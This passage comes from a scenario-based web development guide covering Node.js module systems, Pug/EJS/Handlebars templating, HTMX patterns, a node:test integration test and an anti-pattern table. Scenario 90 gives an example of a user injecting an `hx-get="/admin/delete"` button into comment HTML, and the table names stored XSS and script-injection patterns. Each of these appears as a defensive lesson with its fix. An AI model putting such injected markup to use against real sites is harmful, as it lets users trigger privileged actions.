- **Fix:** Passing `{ async: true }` to `ejs.renderFile` makes the compiled function return a Promise (though best practice is fetching all data in the Express route/service *before* calling `res.render()`, keeping templates synchronous and pure).

#### Scenario 78 (Intermediate — Handlebars): `preventIndent` for `<pre>` / `<code>` Blocks
- **Symptom:** Invoking a Handlebars partial inside an indented `<div>` adds unwanted leading spaces inside a `<pre><code>` block rendered by that partial.
- **Root Cause:** By default, Handlebars indents every line of a partial to match the call-site's indentation.
- **Fix:** Compile with `{ preventIndent: true }` (`Handlebars.compile(src, { preventIndent: true })`).

#### Scenario 79 (Advanced — Nunjucks): `Environment` Isolation for Multi-Tenant Templates
- **Question:** How do you safely render untrusted or tenant-customized Nunjucks templates without leaking global filters or state across tenants?
- **Answer:** Instantiate a separate `new nunjucks.Environment(loader, { autoescape: true })` per tenant configuration (or per feature boundary) instead of mutating the global `nunjucks.configure()` singleton.

#### Scenario 80 (Advanced — HTMX): Lazy-Loading Heavy Dashboard Tabs (`hx-trigger="intersect once"`)
- **Question:** An Incident Detail page has 4 heavy tabs (Logs, Metrics, Audit Trail, Related PRs). How do you load a tab's HTML only when the user scrolls it into view or clicks it, without fetching all 4 on initial page load?
- **Answer:** Render a lightweight skeleton placeholder with `hx-get="/incidents/101/audit-trail" hx-trigger="intersect once" hx-swap="outerHTML"`. The browser's `IntersectionObserver` triggers the HTMX request *once* the moment the element enters the viewport!

#### Scenario 81 (Advanced — HTMX): Server-Side `HX-Retarget` & `HX-Reswap` Error Routing
- **Symptom:** Clicking "Resolve" on `#row-101` (`hx-target="#row-101"`) fails with a `409 Conflict` (already assigned to another engineer). You want the error banner to appear in `#global-toast-area` instead of overwriting `#row-101`!
- **Root Cause:** By default, HTMX swaps into the button's `hx-target`.
- **Fix:** From the Express `409` handler, send response headers:
  ```js
  res.status(409)
    .set('HX-Retarget', '#global-toast-area')
    .set('HX-Reswap', 'innerHTML')
    .render('partials/error-toast', { message: 'Already assigned to another engineer.' });
  ```
  (And allow `409` swap via `htmx:beforeSwap` or `response-targets`.)

#### Scenario 82 (Advanced — JSX/TSX): `ReactNode` vs. `JSX.Element` Return Types
- **Question:** Why does typing a TSX component's `children` as `JSX.Element` fail when someone passes a string (`<Card>Hello</Card>`) or `null`?
- **Answer:** `JSX.Element` only represents a compiled JSX object—not strings, numbers, arrays, booleans, or `null`. Always type `children` as `React.ReactNode` (or `Child` in Hono JSX) so strings, fragments, arrays, and conditional `null`s all type-check cleanly.

#### Scenario 83 (Advanced — Architecture): Incremental Strangler-Fig Migration of Legacy JSP / Thymeleaf / Express Apps with HTMX
- **Question:** You own a 10-year-old Spring MVC + Thymeleaf (or Express + EJS/Pug) monolith. Leadership wants modern SPA-like responsiveness (inline edits, live search, zero full-page reloads) without a 12-month React rewrite. What is your architecture?
- **Answer:**
  1. Add **HTMX** (~14 KB) and `hx-boost="true"` to the shared base layout (`base.pug` / `layout.html`)—instantly turning standard `<a>` links and `<form>`s into smooth AJAX transitions.
  2. Convert the highest-friction pages (search tables, inline status toggles, modals) one endpoint at a time by checking `HX-Request: true` and returning existing **Pug/Thymeleaf fragments** + `Vary: HX-Request`.
  3. Keep 100% of your existing server-side auth, session cookies, validation, and SEO intact—delivering SPA-grade UX in weeks instead of a year!

---

## 16. Debugging Playbook, HTMX Modal Validation Pattern & Scenarios 84–93

### 16.1 Debugging Node.js Module Resolution & HTMX Swaps

#### Debugging ESM & CJS in Node.js
- **Inspect package exports & types before publishing:**
  ```bash
  npx publint
  npx @arethetypeswrong/cli --pack
  ```
- **Trace module resolution in Node.js:**
  ```bash
  NODE_DEBUG=module node src/server.mjs
  ```
- **Check if a `.mjs` file is executed directly vs. imported as a library:**
  In CommonJS, you wrote `if (require.main === module)`. In ESM (`.mjs`), use `import.meta.url` + `pathToFileURL`:
  ```js
  import { pathToFileURL } from 'node:url';

  if (import.meta.url === pathToFileURL(process.argv[1]).href) {
    // Executed directly via `node src/server.mjs`
    startServer();
  }
  ```

#### Debugging HTMX in the Browser
- Enable verbose HTMX lifecycle logging in DevTools Console:
  ```js
  htmx.logAll();
  ```
  This logs every `htmx:configRequest`, `htmx:beforeSwap`, `htmx:afterSwap`, and `htmx:oobAfterSwap` event with target DOM nodes and `XMLHttpRequest` details.

---

### 16.2 Complete Production Pattern: HTMX Modal Form with `422` Validation & `HX-Trigger` Close

A classic real-world workflow is opening a "Create Incident" modal, submitting it, showing inline field errors on `422`, and on `201 Created` prepending the new `<tr>` to `#incident-tbody` *and* closing the modal:

#### Express ESM Route (`src/routes/incidents.mjs` addition)
```js
incidentsRouter.post('/', (req, res) => {
  const title = String(req.body.title ?? '').trim();
  const severity = String(req.body.severity ?? 'SEV-2');

  if (title.length < 5) {
    // Re-render ONLY the form partial with error message and 422 status
    return res.status(422).render('partials/create-incident-form', {
      values: { title, severity },
      error: 'Title must be at least 5 characters.',
    });
  }

  const created = {
    id: `INC-${104 + incidents.length}`,
    title,
    severity,
    status: 'OPEN',
  };
  incidents.unshift(created);

  // Tell HTMX to close modal AND update open-badge OOB!
  res.setHeader('HX-Trigger', 'incidentCreated');
  return res.status(201).render('partials/incident-row-with-oob', {
    inc: created,
    openCount: openCount(),
  });
});
```

#### Pug Form Partial (`src/views/partials/create-incident-form.pug`)
```pug
form#create-incident-form(
  hx-post="/incidents"
  hx-target="#incident-tbody"
  hx-swap="afterbegin"
  hx-target-422="#create-incident-form"
  hx-swap-422="outerHTML"
)
  if error
    p.error(role="alert")= error
  label
    | Title
    input(type="text", name="title", value=values.title, required, minlength="5")
  label
    | Severity
    select(name="severity")
      option(value="SEV-1", selected=values.severity === 'SEV-1') SEV-1
      option(value="SEV-2", selected=values.severity === 'SEV-2') SEV-2
      option(value="SEV-3", selected=values.severity === 'SEV-3') SEV-3
  button(type="submit") Create Incident
```
And in `base.pug`, listen for `document.body.addEventListener('incidentCreated', () => modal.close())`!

---

### 16.3 Final Expert Scenarios (Scenarios 84–93)

#### Scenario 84 (Intermediate — Modules): `ERR_UNKNOWN_FILE_EXTENSION` in Node.js
- **Symptom:** Running `node scripts/seed` (extensionless file) or `node src/app.ts` (without `--experimental-strip-types`) throws `TypeError [ERR_UNKNOWN_FILE_EXTENSION]: Unknown file extension ".ts"` (or `""`).
- **Root Cause:** Node.js ESM loader strictly requires known extensions (`.mjs`, `.js`, `.cjs`, `.json`, `.wasm`) and rejects unknown extensions unless a loader hook (`tsx`) or type-stripping flag is active.
- **Fix:** Give ESM scripts `.mjs` (or `.js` under `"type": "module"`), or run `.ts` files with `npx tsx` / `node --experimental-strip-types`.

#### Scenario 85 (Intermediate — Modules): `data:` URL Dynamic Imports for Runtime-Generated ESM
- **Question:** How can you dynamically evaluate a generated ES Module string in Node.js without writing a temporary file to disk?
- **Answer:** Use a `data:text/javascript` URL with `import()`:
  ```js
  const code = 'export const double = (n) => n * 2;';
  const mod = await import(`data:text/javascript;base64,${Buffer.from(code).toString('base64')}`);
  console.log(mod.double(21)); // 42
  ```

#### Scenario 86 (Intermediate — Pug): Buffered (`//`) vs. Unbuffered (`//-`) Comments
- **Symptom:** Developer comments in `.pug` (`// TODO: refactor auth check`) show up in the browser's "View Page Source" HTML!
- **Root Cause:** In Pug, `//` creates a **buffered HTML comment** (`<!-- TODO: refactor auth check -->`).
- **Fix:** Use **`//-`** for internal template comments that must never be shipped to clients!

#### Scenario 87 (Intermediate — Pug): `doctype html` vs. `doctype xml` Self-Closing Tags
- **Question:** Why does `<br/>` vs `<br>` or `<div/>` behave differently when `doctype xml` is set in Pug?
- **Answer:** Under `doctype html` (HTML5), Pug outputs `<br>` and forbids self-closing non-void tags (`<div></div>`). Under `doctype xml`, Pug outputs XML-compliant self-closing tags (`<br/>`, `<item/>`), which is essential when using Pug to generate **RSS feeds, Sitemaps, or SVG**!

#### Scenario 88 (Intermediate — HTMX): `hx-params` Filtering Out Sensitive or Unwanted Fields
- **Question:** You have a form with 10 fields, and one button inside it should send *only* `incidentId` and `reason` (excluding the other 8 fields). How do you do this in HTMX?
- **Answer:** Use `hx-params="incidentId,reason"` (allowlist), `hx-params="not password"` (denylist), or `hx-params="none"` (send zero parameters).

#### Scenario 89 (Intermediate — HTMX): `hx-validate="true"` on Non-Form Elements
- **Symptom:** Clicking `<button hx-post="/save" hx-include="#email-input">Save</button>` submits even though `#email-input` has `required` and is empty!
- **Root Cause:** HTML5 constraint validation only runs automatically on `<form>` submit events, not on standalone `<button hx-post>` clicks.
- **Fix:** Either wrap in `<form hx-post="/save">` with `<button type="submit">`, or add `hx-validate="true"` on the element.

#### Scenario 90 (Intermediate — HTMX): `hx-disable` to Prevent HTMX Processing Untrusted User HTML
- **Symptom:** A wiki or comment section renders sanitized user HTML, and a clever user submits `<button hx-get="/admin/delete">Click me</button>` inside their comment!
- **Root Cause:** Even if `<script>` tags are stripped, if `htmx.process()` scans user-generated HTML containing `hx-*` attributes, HTMX will wire them up!
- **Fix:** Wrap all user-generated HTML containers in **`hx-disable`** (`div(hx-disable)!= sanitizedCommentHtml`)—HTMX completely ignores `hx-*` attributes inside any `hx-disable` subtree, *and* strip `hx-*` attributes in your `sanitize-html` config!

#### Scenario 91 (Advanced — JSX/TSX): `className` (React) vs. `class` (Preact / Hono / Solid)
- **Symptom:** Copying HTML/Pug into React TSX triggers warnings for `class="..."` and `for="..."`, whereas Hono/Solid/Preact accept `class="..."`.
- **Root Cause:** React JSX maps props to DOM **JavaScript property names** (`element.className`, `label.htmlFor`) because `class` and `for` were reserved JS keywords in ES5. Newer runtimes (Hono JSX, SolidJS, Preact) map `class` directly to HTML attributes.

#### Scenario 92 (Advanced — Modules): `module.createRequire` vs. `import()` Performance in Hot Paths
- **Question:** Should you call `createRequire(import.meta.url)` inside a request handler?
- **Answer:** No—call `const require = createRequire(import.meta.url)` **once at module top-level** (and ideally resolve/import dependencies once at startup), never inside per-request Express handlers.

#### Scenario 93 (Advanced — Cross-Cutting): Choosing Between CJS, ESM, Pug, EJS, Handlebars, Nunjucks, HTMX & TSX in 60 Seconds
- **Summary Rule:**
  1. **Node.js Module System:** Start every new project with **`"type": "module"`** (`.js` as ESM, `.cjs` only for legacy tool configs). Use `"exports"` with `"types"` first and `"default"` last for libraries.
  2. **Server-Rendered Portal:** Use **Express/Fastify + Pug (or Nunjucks / Hono TSX) + HTMX** for internal consoles, CRUD dashboards, and SEO-first portals—always setting `Vary: HX-Request`, `hx-history="false"` on PII, and `hx-disable` around user HTML.
  3. **Rich Client App:** Use **React / Vue 3 / Angular / Ember** with TSX/SFCs when offline state, complex client-side canvas/drag-and-drop, or multi-panel real-time state demands a full SPA.

---

## 17. End-to-End HTTP Integration Testing (`node:test`) & Anti-Pattern Reference

### 17.1 Full HTTP Integration Test for the ESM + Express + Pug + HTMX Portal

Using Node.js's built-in `node:test`, `node:assert/strict`, and native `fetch()` (Node 18+), you can test the entire Express + Pug + HTMX pipeline without external test frameworks:

```js
// tests/portal-http.test.mjs
import { describe, it, before, after } from 'node:test';
import assert from 'node:assert/strict';
import express from 'express';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { incidentsRouter } from '../src/routes/incidents.mjs';

const __dirname = dirname(fileURLToPath(import.meta.url));

describe('Incident Triage Portal HTTP + HTMX Integration', () => {
  let server;
  let baseUrl;

  before(async () => {
    const app = express();
    app.use(express.urlencoded({ extended: false }));
    app.set('views', join(__dirname, '..', 'src', 'views'));
    app.set('view engine', 'pug');
    app.use('/incidents', incidentsRouter);

    await new Promise((resolve) => {
      server = app.listen(0, '127.0.0.1', () => {
        const addr = server.address();
        baseUrl = `http://127.0.0.1:${addr.port}`;
        resolve();
      });
    });
  });

  after(async () => {
    await new Promise((resolve) => server.close(resolve));
  });

  it('returns full HTML document for normal browser GET /incidents', async () => {
    const res = await fetch(`${baseUrl}/incidents`);
    const html = await res.text();

    assert.equal(res.status, 200);
    assert.equal(html.includes('<!DOCTYPE html>'), true);
    assert.equal(html.includes('Incident Ops Portal'), true);
  });

  it('returns ONLY <tr> rows partial when HX-Request: true is sent', async () => {
    const res = await fetch(`${baseUrl}/incidents?q=Redis`, {
      headers: { 'HX-Request': 'true' },
    });
    const html = await res.text();

    assert.equal(res.status, 200);
    assert.equal(html.includes('<!DOCTYPE html>'), false);
    assert.equal(html.includes('Checkout Redis Timeout'), true);
    assert.equal(html.includes('PDF Invoice Queue Lag'), false);
  });

  it('returns 422 validation partial on short incident title', async () => {
    const body = new URLSearchParams({ title: 'Bad', severity: 'SEV-1' });
    const res = await fetch(`${baseUrl}/incidents`, {
      method: 'POST',
      headers: {
        'HX-Request': 'true',
        'Content-Type': 'application/x-www-form-urlencoded',
      },
      body,
    });
    const html = await res.text();

    assert.equal(res.status, 422);
    assert.equal(html.includes('Title must be at least 5 characters.'), true);
  });

  it('creates incident, returns 201 + OOB badge + HX-Trigger header', async () => {
    const body = new URLSearchParams({ title: 'API Gateway 502 Spike', severity: 'SEV-1' });
    const res = await fetch(`${baseUrl}/incidents`, {
      method: 'POST',
      headers: {
        'HX-Request': 'true',
        'Content-Type': 'application/x-www-form-urlencoded',
      },
      body,
    });
    const html = await res.text();

    assert.equal(res.status, 201);
    assert.equal(res.headers.get('hx-trigger'), 'incidentCreated');
    assert.equal(html.includes('API Gateway 502 Spike'), true);
    assert.equal(html.includes('hx-swap-oob="true"'), true);
  });
});
```

---

### 17.2 Anti-Pattern Hall of Shame (Quick Review Before Code Reviews)

| Category | Anti-Pattern | Why It Breaks | Production Fix |
| --- | --- | --- | --- |
| **CJS** | `exports = fn` | Leaves `module.exports` as `{}` | `module.exports = fn` |
| **ESM** | `import x from './x'` (no ext) | `ERR_MODULE_NOT_FOUND` in Node ESM | `import x from './x.mjs'` |
| **ESM** | `__dirname` in `.mjs` | `ReferenceError` | `import.meta.dirname` or `fileURLToPath` |
| **ESM** | `"default"` first in `"exports"` | Short-circuits `"import"`/`"require"` | Always put `"default"` last |
| **Pug** | `p!= userBio` / `!{userBio}` | Stored XSS | `p= userBio` or `sanitizeHtml()` |
| **Pug** | `script. const x = !{JSON.stringify(d)}` | `</script>` injection | Escape `<` -> `\u003c` or `<script type="application/json">` |
| **EJS** | `<%= include('nav') %>` | Escapes HTML tags literally | `<%- include('nav') %>` (only for trusted partials) |
| **Handlebars** | Passing Mongoose `Document` directly | Prototype access blocked -> blank fields | `.lean()` or plain DTOs |
| **HTMX** | Branching on `HX-Request` without `Vary` | CDN/browser serves partial on full-page load | `res.setHeader('Vary', 'HX-Request')` |
| **HTMX** | Rendering user HTML without `hx-disable` | Attacker injects `hx-get` buttons | `<div hx-disable>` + strip `hx-*` attributes |
| **JSX** | `{items.length && <List />}` | Renders stray `"0"` when empty | `{items.length > 0 && <List />}` |

---

### 17.3 Production Deployment & Observability Checklist (ESM + Pug + HTMX)

1. **Node.js Runtime Flags:**
   - Start with `node --enable-source-maps --env-file=.env src/server.mjs` (or `--import ./src/otel.mjs` for OpenTelemetry tracing before ESM graphs load).
   - Pin `"engines": { "node": ">=20.11.0" }` in `package.json` so `import.meta.dirname` and `node:test` are guaranteed.
2. **Express / Fastify View Caching:**
   - Verify `NODE_ENV=production` is set in your container (`ENV NODE_ENV=production`) so Express enables `view cache` and Pug/Nunjucks/EJS compile templates **once** at startup instead of re-reading disk on every request.
3. **Structured Request Logging for HTMX:**
   - Log `hxRequest: req.get('HX-Request') === 'true'` and `hxTarget: req.get('HX-Target')` in your Pino/Winston access logs so you can distinguish partial HTMX swaps from full-page navigations when debugging latency or 4xx/5xx spikes.
4. **Static Asset Hashing:**
   - Serve `/public/styles.[hash].css` and `/vendor/htmx-2.0.4.min.js` with `Cache-Control: public, max-age=31536000, immutable` while keeping HTML routes `Cache-Control: no-store` (or `private, must-revalidate` + `Vary: HX-Request`).

---

### 17.4 Bonus Scenarios (Scenarios 94–95)

#### Scenario 94 (Advanced — Modules): Wildcard Subpath `"exports"` (`"./components/*"`)
- **Question:** How do you expose a whole folder of ESM modules in `package.json` `"exports"` without listing every single file individually, while still hiding `src/internal/`?
- **Answer:** Use wildcard `"*"` pattern matching in `"exports"`:
  ```json
  {
    "exports": {
      ".": "./dist/index.mjs",
      "./components/*": "./dist/components/*.mjs"
    }
  }
  ```
  Consumers can `import { Badge } from '@acme/ui/components/badge';` (or `.mjs` depending on pattern), while `@acme/ui/internal/secret` remains blocked with `ERR_PACKAGE_PATH_NOT_EXPORTED`.

#### Scenario 95 (Advanced — HTMX): Scroll Position Control (`hx-swap="innerHTML show:top"` / `scroll:top`)
- **Symptom:** Clicking a "Next Page" button at the bottom of a long incident table swaps `#incident-tbody`, leaving the user stranded at the bottom of the page instead of scrolling back to the top of the table.
- **Root Cause:** `hx-swap="innerHTML"` preserves the current window scroll position by default.
- **Fix:** Append scroll modifiers directly in `hx-swap`:
  - `hx-swap="innerHTML show:#incident-table:top"` scrolls `#incident-table` into view at the top after the swap.
  - `hx-swap="innerHTML scroll:top"` scrolls the target container itself to `scrollTop = 0`.

#### Scenario 96 (Advanced — Modules): `<link rel="modulepreload">` for Deep ESM Dependency Waterfalls
- **Symptom:** A browser page loading `<script type="module" src="/app.mjs">` shows a slow network waterfall (`app.mjs` -> `router.mjs` -> `views.mjs` -> `utils.mjs` fetched sequentially).
- **Root Cause:** Without a bundler, the browser only discovers nested `import`s *after* downloading and parsing each parent `.mjs` file.
- **Fix:** Emit `<link rel="modulepreload" href="/router.mjs">` tags in your Pug/Nunjucks `<head>` for critical-path modules so the browser downloads and parses the entire ESM dependency graph in parallel!
